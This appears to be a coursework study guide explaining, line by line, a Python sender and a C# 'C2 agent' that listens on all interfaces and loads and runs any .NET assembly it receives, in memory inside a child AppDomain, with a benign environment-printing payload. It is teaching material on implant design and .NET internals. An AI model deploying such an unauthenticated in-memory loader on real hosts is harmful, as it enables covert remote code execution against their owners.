# Part 1 — Core concepts (the "why")

Before the line-by-line, here are the 6 ideas the whole assignment rests on.

### 1. C2 (Command & Control)
A **C2 architecture** has two roles:
- **C2 server** — the operator's box. Decides *what* to run.
- **C2 agent (implant)** — the victim-side program. Listens, receives, executes.

Real-world C2 agents receive *tasks* (shell commands, files, DLLs). In this assignment the task is a **whole .NET assembly** — the agent's job is to load and run it. That's a "stager-less, in-memory execution" pattern, which is exactly why AppDomain matters.

### 2. TCP is a byte stream — no message boundaries
`NetworkStream` (C#) and `socket.sendall` (Python) give you **ordered, reliable bytes**, but **no framing**. The receiver has *no idea* how many bytes the sender will send unless either:

- the length is sent first (length-prefixed protocol), or
- the sender **half-closes** the socket, so the receiver sees EOF.

This code uses the **EOF method**: Python calls `shutdown(SHUT_WR)`, which sends a TCP **FIN**, so `stream.Read(...)` in C# returns `0` and the loop terminates. This is the single most important detail for "zero loss" — without it the agent blocks forever.

### 3. `AppDomain` — what it actually is
An **AppDomain** is a logical, isolated container *inside a single OS process* that hosts .NET assemblies. Historically it provided three things:

| Feature | Meaning |
|---|---|
| **Isolation** | Types/statics are separate; a crash in one domain doesn't corrupt another. |
| **Config boundary** | Each domain has its own config file, base directory, evidence. |
| **Unloadability** | `AppDomain.Unload()` destroys the whole domain and reclaims *all* its assemblies — something you cannot do for an assembly loaded into the default domain. |

Important nuance for your report: **since .NET Framework 4.0, AppDomains are *not* a security sandbox** — Code Access Security (CAS) was removed. So AppDomain is used here for **isolation + unloadability**, not for security. (In .NET Core 3.0+ `AppDomain.CreateDomain` throws `PlatformNotSupportedException`; the modern replacement is `AssemblyLoadContext`. Your code is correctly targeting **.NET Framework 4.x**.)

**Why the assignment asks for it:** an assembly loaded into the *default* domain is stuck there for the life of the process. Loading it into a **child domain** lets the agent (a) keep the payload separated from its own state, and (b) cleanly discard it afterwards.

### 4. `MarshalByRefObject` — the bridge across domains
You **cannot** call a method on an object that lives in another domain directly — the CLR blocks object references from crossing domain boundaries. Two escape hatches exist:

- **`[Serializable]`** — object is *copied* into the target domain (by value).
- **`MarshalByRefObject`** — object *stays* in its home domain; the caller receives a **transparent proxy** and every method call is **remoted** back to the home domain.

We need the second: `AssemblyRunner` must execute *inside* `PayloadDomain`, not inside the default domain. So:

```csharp
AssemblyRunner runner = (AssemblyRunner)domain.CreateInstanceAndUnwrap(
    typeof(AssemblyRunner).Assembly.FullName,   // which assembly
    typeof(AssemblyRunner).FullName);            // which type
```

`CreateInstanceAndUnwrap` **constructs the object inside `domain`** and returns a proxy. When you then call `runner.Run(payload)`, the CLR marshals the call into `PayloadDomain`, runs it there, and marshals the (void) result back. That is the entire trick.

> ⚠️ **What NOT to do:** `domain.Load(byte[])` called from the *parent* domain is a known trap — it can end up loading the assembly into the **default** domain, defeating unload. The `MarshalByRefObject` pattern is the correct, examinable solution. Put this sentence in your report — it's what separates a "I copied a StackOverflow snippet" answer from an "I understand it" answer.

### 5. Reflection — running code you didn't compile against
At compile time the agent has **never seen** the payload's types. Reflection is how you bridge that:

- `Assembly.Load(byte[])` → get an `Assembly` from raw bytes.
- `assembly.EntryPoint` → the `MethodInfo` for `Main`.
- `MethodInfo.Invoke(null, args)` → call it. `null` = static method; `args` = parameter array.

This is why **any** standard C# assembly works — the agent never needs to reference it.

### 6. Byte-exact transfer
The pipe is `Python file → socket → MemoryStream → Assembly.Load` with **no decoding, no re-encoding**. `sendall` guarantees every byte is handed to the kernel; the read loop guarantees every byte is drained; `Assembly.Load` consumes the `byte[]` directly. That's the "zero loss" claim — the DLL is reconstructed *bit-for-bit* in RAM, never touches disk.

---

# Part 2 — Line-by-line walkthrough

## `main.py`

| Line | What it does | Why |
|---|---|---|
| `import socket, sys` | Stdlib TCP + argv | No third-party deps. |
| `def send_assembly(path, host="localhost", port=12345):` | The C2 "send" routine | One function = one job. |
| `with open(path, "rb") as f: data = f.read()` | Read the compiled `.exe` as **raw bytes** | `"rb"` is critical — text mode would mangle CRLF/encoding and corrupt the PE. `with` guarantees the handle closes. |
| `print(... len(data) ...)` | Log size | Sanity check: PE files are thousands of bytes, not ~175. |
| `s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)` | IPv4 + TCP socket | `SOCK_STREAM` = TCP. |
| `s.connect((host, port))` | TCP 3-way handshake | Blocks until the agent's `AcceptTcpClient()` returns. |
| `s.sendall(data)` | Send every byte | `send()` may send *fewer* bytes than you asked; `sendall()` loops internally until done. |
| `s.shutdown(socket.SHUT_WR)` | Half-close: send **FIN**, keep read side | This is the **EOF signal**. Without it, the C# read loop never terminates. |
| `s.close()` | Release the fd | Cleanup. |
| `if __name__ == "__main__": ... sys.argv[1] ...` | Allow `python main.py payload.exe` | Small usability win. |

## `main.cs`

### `AssemblyRunner` class

| Line | What it does | Why |
|---|---|---|
| `public class AssemblyRunner : MarshalByRefObject` | Base class that permits cross-domain proxying | **Without this, `CreateInstanceAndUnwrap` throws** `SerializationException`. |
| `public void Run(byte[] assemblyBytes)` | The single entry method called across domains | Kept minimal on purpose — every byte in the argument is marshalled. |
| `Assembly asm = Assembly.Load(assemblyBytes);` | Load IL from bytes into the **current domain** | Since `Run` executes *inside* `PayloadDomain`, this load lands in `PayloadDomain`. No temp file. |
| `MethodInfo entry = asm.EntryPoint;` | Grab the `Main` method | `EntryPoint` is the exact method the CLR would call if you double-clicked the exe. `null` for libraries. |
| `if (entry == null) { foreach (Type t in asm.GetTypes()) ... }` | Fallback for **.dll** payloads | A library has no `EntryPoint`; we scan every type for a public static `Main`. |
| `BindingFlags.Public \| BindingFlags.Static` | Match `public static Main` | Covers all four legal `Main` signatures (`void`/`int`, no-arg/`string[]`). |
| `if (entry.GetParameters().Length == 0) entry.Invoke(null, null);` | Call `Main()` | `null` target = static method; `null` args = no parameters. |
| `else entry.Invoke(null, new object[] { new string[0] });` | Call `Main(string[])` | The `object[]` is the **parameter list**; its single element is the (empty) `string[]`. |
| `Console.WriteLine("[!] No entry point found")` | Graceful failure | Assignment robustness — don't crash on a bad payload. |

### `C2Agent` class

| Line | What it does | Why |
|---|---|---|
| `TcpListener listener = new TcpListener(IPAddress.Any, 12345);` | Bind to all interfaces | `IPAddress.Any` = `0.0.0.0`, so a real remote host could reach it. |
| `listener.Start();` | Enter listening state | Enables the kernel accept queue. |
| `Console.WriteLine("C2 Agent listening ...")` | Operator feedback | So you can tell the agent is up before sending. |
| `TcpClient client = listener.AcceptTcpClient();` | **Blocks** until Python connects | One-shot: this agent serves exactly one payload per run. |
| `NetworkStream stream = client.GetStream();` | Get a `Stream` over the socket | `NetworkStream` gives you `Read`/`Write` but **no `Length`** — you cannot `new byte[stream.Length]`. |
| `using (MemoryStream ms = new MemoryStream()) { ... }` | Growable in-memory buffer | Pays out one `Read` at a time, no size guess needed. |
| `byte[] buf = new byte[8192];` | 8 KB receive chunk | Standard page-ish size; small enough to start fast, large enough to be efficient. |
| `while ((n = stream.Read(buf, 0, buf.Length)) > 0) ms.Write(buf, 0, n);` | **Read until EOF** | Each `Read` returns *whatever is currently buffered* (0…8192 bytes) — never assume one read = whole payload. `0` means FIN arrived. |
| `payload = ms.ToArray();` | Flatten to `byte[]` | `Assembly.Load` takes a contiguous array. |
| `AppDomain domain = AppDomain.CreateDomain("PayloadDomain");` | Create the isolated child domain | The `FriendlyName` "PayloadDomain" is what your test payload prints. |
| `AssemblyRunner runner = (AssemblyRunner)domain.CreateInstanceAndUnwrap(...)` | Instantiate `AssemblyRunner` **inside** `domain`, return a proxy | The two `typeof(...)` strings are the assembly name and the full type name — the CLR uses them to locate the type *in the target domain*. |
| `runner.Run(payload);` | Call `Run` — runs in `PayloadDomain` | Transparent proxy → remoting call → executes in the child domain. |
| `catch (Exception ex) { Console.WriteLine("[!] " + ex.GetType().Name + ": " + ex.Message); }` | Don't let a bad payload kill the agent | The agent survives and still unloads. |
| `finally { AppDomain.Unload(domain); ... }` | **Always** unload | `finally` guarantees cleanup even on exception. `Unload` tears down every assembly/static created in `PayloadDomain`. |
| `client.Close(); listener.Stop();` | Release socket + port | Lets you re-run without `Address already in use`. |

## `payload.cs`

| Line | What it does | Why |
|---|---|---|
| `public class DynamicAssembly` | Public, no namespace | Must match `GetType(...)` / be discoverable by `EntryPoint`. |
| `public static void Main(string[] args)` | Standard entry point | Satisfies the two-arg `Invoke` branch in `AssemblyRunner`. |
| `Console.WriteLine("=== Payload executed ===")` | Visible banner | Proves the payload ran at all. |
| `Console.WriteLine("Domain : " + AppDomain.CurrentDomain.FriendlyName);` | **The key line** | Prints `PayloadDomain` — direct proof `CreateInstanceAndUnwrap` put it in the child domain. This is your evidence for the viva. |
| `MachineName`, `UserName`, `OSVersion`, `Version`, `Is64BitProcess`, `CurrentDirectory` | Environment info | Show the payload has real host access — good demo material. |
| `while (true) { ... Console.ReadLine() ... }` | Interactive loop | Only works because `AppDomain` is **in-process** → the payload shares `main.exe`'s stdin/stdout. This is the clearest demonstration that it's not a subprocess. |
| `if (line == null \|\| line.Trim().ToLower() == "exit") break;` | Exit condition | `line == null` handles piped/EOF stdin; `"exit"` gives a clean way to return control so `AppDomain.Unload` runs visibly. |

---
